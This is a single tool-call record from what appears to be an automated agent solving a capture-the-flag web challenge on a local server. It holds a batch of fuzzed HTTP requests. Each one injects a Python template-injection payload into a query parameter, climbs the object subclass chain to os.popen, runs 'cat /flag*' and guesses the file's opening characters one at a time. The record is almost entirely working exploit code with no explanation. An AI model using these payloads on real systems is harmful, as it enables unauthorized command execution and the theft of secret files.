# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":10,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":40,"max-requests":12,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27fla%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag{%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag_%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag-%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag0%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag1%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag4%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flagd%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flaga%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flagb%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flagc%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().startswith(%27flag2%27)*100"]}},"identifier":"flag_prefix4_candidates"}
```

